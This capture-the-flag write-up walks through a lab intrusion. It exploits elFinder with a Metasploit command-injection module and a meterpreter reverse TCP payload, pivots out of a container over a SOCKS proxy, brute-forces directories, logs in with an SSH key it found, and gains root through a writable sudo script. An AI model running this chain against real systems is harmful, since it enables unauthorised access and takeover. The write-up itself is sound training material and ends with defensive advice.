# 🧠 CTF Write-up — elFinder Exploitation & Container Pivoting
# 📌 Enumeration

## 🔎 Nmap Scan

```bash
nmap -sCV -v <IP>
```

### Flags Used:
- `-sC` — default scripts
- `-sV` — version detection
- `-v` — verbose output

The scan revealed an open HTTP service on port 80.

---

# 🌐 Web Enumeration

Browsing the web service revealed a vulnerable version of **elFinder** file manager.

Search for available exploits in Metasploit:

```bash
search elfinder
```

Use the following module:

```bash
use exploit/unix/webapp/elfinder_archive_cmd_injection
```

---

# 💣 Exploitation

Configuration:

```bash
set RHOSTS <IP>
set RPORT 80
set LHOST tun0
set PAYLOAD linux/x86/meterpreter_reverse_tcp
run
```

After execution, a **Meterpreter session** is obtained.

---

# 🐳 Container Foothold

The initial shell lands inside a container.  
Direct container escape is not possible, so pivoting is required.

Background the session:

```bash
bg
```

---

# 🔄 Pivoting

## ➤ Add Route to Internal Network

```bash
use post/multi/manage/autoroute
set SESSION <id>
run
```

## ➤ Start SOCKS5 Proxy

```bash
use auxiliary/server/socks_proxy
set VERSION 5
set SRVPORT 9050
run
```

Verify running jobs:

```bash
jobs
```

---

# 🌍 Internal Network Scanning

Edit `/etc/proxychains4.conf`:

```
socks5 127.0.0.1 9050
```

Scan internal host:

```bash
sudo proxychains nmap -sT -Pn <Internal_IP>
```

### Why these flags?
- `-sT` — TCP connect scan (required over proxy)
- `-Pn` — disable ping (host discovery may fail internally)

Port 80 is ignored (same elFinder service).

---

# 🌐 Web Service on Port 8000

Configure SOCKS proxy in the browser.

Navigate to:

```
http://<Internal_IP>:8000
```

A new web application is discovered.

---

# 📂 Directory Bruteforcing

```bash
ffuf -u http://<Internal_IP>:8000/FUZZ \
-w /path/to/wordlist \
-x socks5://127.0.0.1:9050 \
-t 10 -ic -c
```

Discovered directory:

```
/ssh
```

---

# 🔐 SSH Access

Inside the `/ssh` directory:
- Private key found
- Username: `wplover`

Connect via:

```bash
ssh -i key wplover@<Internal_IP>
```

---

# 🔼 Privilege Escalation

Check sudo permissions:

```bash
sudo -l
```

Output shows:

```
(script.py) NOPASSWD
```

Since we own the directory containing `script.py`, we can:

1. Remove the original file  
2. Create a new malicious script:

```python
import os
os.system("/bin/bash")
```

Execute:

```bash
sudo python3 script.py
```

Root shell obtained.

---

# 🔥 Attack Chain Summary

1. Nmap → elFinder identified
2. RCE via Metasploit
3. Shell inside container
4. Pivot with autoroute + SOCKS proxy
5. Internal network scan
6. Directory brute-force
7. SSH access
8. Sudo misconfiguration exploitation
9. Root access

---

# 🛡 Defensive Considerations

- Update elFinder to a patched version
- Restrict internal service exposure
- Avoid writable directories containing privileged scripts
- Harden sudoers configuration
- Proper container isolation

---

# 🧩 Lessons Learned

- Pivoting is a critical skill in real-world engagements
- Always check `sudo -l`
- Non-standard ports often hide key services
- Containers are not a security boundary by default

---
